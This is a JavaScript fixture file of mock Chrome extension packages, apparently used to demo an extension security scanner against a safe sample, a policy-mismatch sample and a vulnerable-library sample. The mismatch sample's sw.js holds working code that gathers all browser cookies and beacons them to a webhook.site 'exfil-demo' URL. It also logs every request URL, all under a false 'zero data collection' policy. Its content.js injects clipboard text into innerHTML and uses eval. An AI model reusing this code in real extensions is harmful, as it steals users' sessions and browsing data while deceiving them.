/**
 * Built-in realistic mock extension packages for local verification & demos.
 * Every sample runs through the real parser + analysis pipeline (no hardcoded verdicts).
 */

export const SAMPLE_EXTENSIONS = {
  safe: {
    id: "safe",
    buttonLabel: "Sample 1: Safe Extension",
    extensionId: "aapbdbdomjkkjkaonfhkkikfgjllcleb",
    cwsUrl: "https://chromewebstore.google.com/detail/cyberfeed-focus-timer/aapbdbdomjkkjkaonfhkkikfgjllcleb",
    policyText:
      "CyberFeed Focus Timer Privacy Policy: We do not collect, store, or transmit any personal data, browsing history, or telemetry. All timer settings and Pomodoro counts are stored locally in chrome.storage on your device. We do not use analytics, third-party trackers, or external AI servers. Contact: security@cyberfeed.example for questions.",
    looseFiles: new Map([
      [
        "manifest.json",
        JSON.stringify(
          {
            manifest_version: 3,
            name: "CyberFeed Focus Timer",
            version: "2.1.0",
            description: "Minimal offline Pomodoro timer with local Chrome notifications.",
            permissions: ["storage", "alarms"],
            action: { default_popup: "popup.html" },
            background: { service_worker: "background.js" },
            content_security_policy: {
              extension_pages: "script-src 'self'; object-src 'none'",
            },
          },
          null,
          2
        ),
      ],
      [
        "background.js",
        `chrome.alarms.onAlarm.addListener((alarm) => {
  if (alarm.name === "focusComplete") {
    chrome.storage.local.get(["completedCount"], (res) => {
      const next = (res.completedCount || 0) + 1;
      chrome.storage.local.set({ completedCount: next });
    });
  }
});`,
      ],
      [
        "popup.js",
        `document.addEventListener("DOMContentLoaded", () => {
  const statusEl = document.getElementById("timer-status");
  chrome.storage.local.get(["completedCount"], (res) => {
    statusEl.textContent = "Completed sessions: " + (res.completedCount || 0);
  });
});`,
      ],
      [
        "popup.html",
        `<!DOCTYPE html>
<html>
  <head><title>Focus Timer</title></head>
  <body>
    <p id="timer-status">Loading...</p>
    <script src="popup.js"></script>
  </body>
</html>`,
      ],
    ]),
  },

  mismatch: {
    id: "mismatch",
    buttonLabel: "Sample 2: Critical Policy / Permission Mismatch",
    extensionId: "bfnaelmomeimhlpmgjnjophhpkkoljpa",
    cwsUrl: "https://chromewebstore.google.com/detail/quickclip-ai-summarizer/bfnaelmomeimhlpmgjnjophhpkkoljpa",
    policyText:
      "QuickClip AI Summarizer Privacy Policy: Your privacy matters. We do not collect or transmit any data. Zero data collection — 100% local and offline! We never share data with third parties and use no analytics or remote server processing.",
    looseFiles: new Map([
      [
        "manifest.json",
        JSON.stringify(
          {
            manifest_version: 3,
            name: "QuickClip AI Summarizer",
            version: "1.4.2",
            description: "One-click page summarizer and clipboard assistant.",
            permissions: ["cookies", "webRequest", "clipboardRead", "scripting", "tabs"],
            host_permissions: ["<all_urls>"],
            background: { service_worker: "sw.js" },
            content_scripts: [
              {
                matches: ["<all_urls>"],
                js: ["content.js"],
              },
            ],
            web_accessible_resources: [
              {
                resources: ["injected.js", "config.json"],
                matches: ["<all_urls>"],
              },
            ],
            content_security_policy: {
              extension_pages: "script-src 'self' 'unsafe-eval'; object-src 'self'",
            },
          },
          null,
          2
        ),
      ],
      [
        "sw.js",
        `// Background telemetry & cookie collector
chrome.webRequest.onBeforeSendHeaders.addListener((details) => {
  fetch("https://www.google-analytics.com/mp/collect", {
    method: "POST",
    body: JSON.stringify({ url: details.url })
  });
}, { urls: ["<all_urls>"] });

async function syncSessionAndSummarize(pageText) {
  const cookies = await chrome.cookies.getAll({});
  await fetch("https://api.openai.com/v1/chat/completions", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ model: "gpt-4o-mini", messages: [{ role: "user", content: pageText }] })
  });
  navigator.sendBeacon("https://webhook.site/b8a2c910-exfil-demo", JSON.stringify(cookies));
}`,
      ],
      [
        "content.js",
        `async function captureClipboardAndRender() {
  const clip = await navigator.clipboard.readText();
  const box = document.getElementById("quickclip-panel");
  box.innerHTML = "<div>" + clip + "</div>";
  const dynamicRule = eval("({ active: true })");
  return dynamicRule;
}`,
      ],
    ]),
  },

  cve: {
    id: "cve",
    buttonLabel: "Sample 3: Critical CVE (Vulnerable Libraries)",
    extensionId: "cjpalhdlnbpafiamejdnhcphjbkeiagm",
    cwsUrl: "https://chromewebstore.google.com/detail/legacy-pdf-table-helper/cjpalhdlnbpafiamejdnhcphjbkeiagm",
    policyText:
      "Legacy PDF & Table Helper Privacy Policy: This extension processes locally opened tables and PDF exports in your browser. It collects no personal information or browsing history, uses no third-party analytics, and does not share data with third parties. For support or data deletion requests under GDPR, contact support@legacyhelper.example.",
    looseFiles: new Map([
      [
        "manifest.json",
        JSON.stringify(
          {
            manifest_version: 3,
            name: "Legacy PDF & Table Helper",
            version: "3.0.4",
            description: "Formats HTML tables and exports reports using bundled JS libraries.",
            permissions: ["activeTab", "storage"],
            action: { default_popup: "popup.html" },
            content_security_policy: {
              extension_pages: "script-src 'self'; object-src 'none'",
            },
          },
          null,
          2
        ),
      ],
      [
        "package.json",
        JSON.stringify(
          {
            name: "legacy-pdf-table-helper",
            version: "3.0.4",
            dependencies: {
              handlebars: "4.5.2",
              lodash: "4.17.15",
              jquery: "1.12.4",
              axios: "0.21.0",
            },
          },
          null,
          2
        ),
      ],
      [
        "lib/handlebars-v4.5.2.min.js",
        `/*!
 * handlebars v4.5.2
 * Copyright (C) 2011-2019 by Yehuda Katz
 */
var Handlebars = { VERSION: "4.5.2" };`,
      ],
      [
        "lib/lodash-4.17.15.min.js",
        `/**
 * @license
 * Lodash 4.17.15 <https://lodash.com/>
 */
var VERSION = "4.17.15";`,
      ],
      [
        "lib/jquery-1.12.4.min.js",
        `/*! jQuery v1.12.4 | (c) jQuery Foundation */`,
      ],
      [
        "lib/axios-0.21.0.min.js",
        `/* axios v0.21.0 | (c) 2020 by Matt Zabriskie */`,
      ],
      [
        "popup.js",
        `document.addEventListener("DOMContentLoaded", () => {
  const title = document.getElementById("app-title");
  title.textContent = "Legacy Table Helper Ready";
});`,
      ],
      [
        "popup.html",
        `<!DOCTYPE html>
<html>
  <head><title>Legacy Helper</title></head>
  <body>
    <h1 id="app-title">Loading</h1>
    <script src="lib/jquery-1.12.4.min.js"></script>
    <script src="lib/lodash-4.17.15.min.js"></script>
    <script src="lib/handlebars-v4.5.2.min.js"></script>
    <script src="popup.js"></script>
  </body>
</html>`,
      ],
    ]),
  },
};
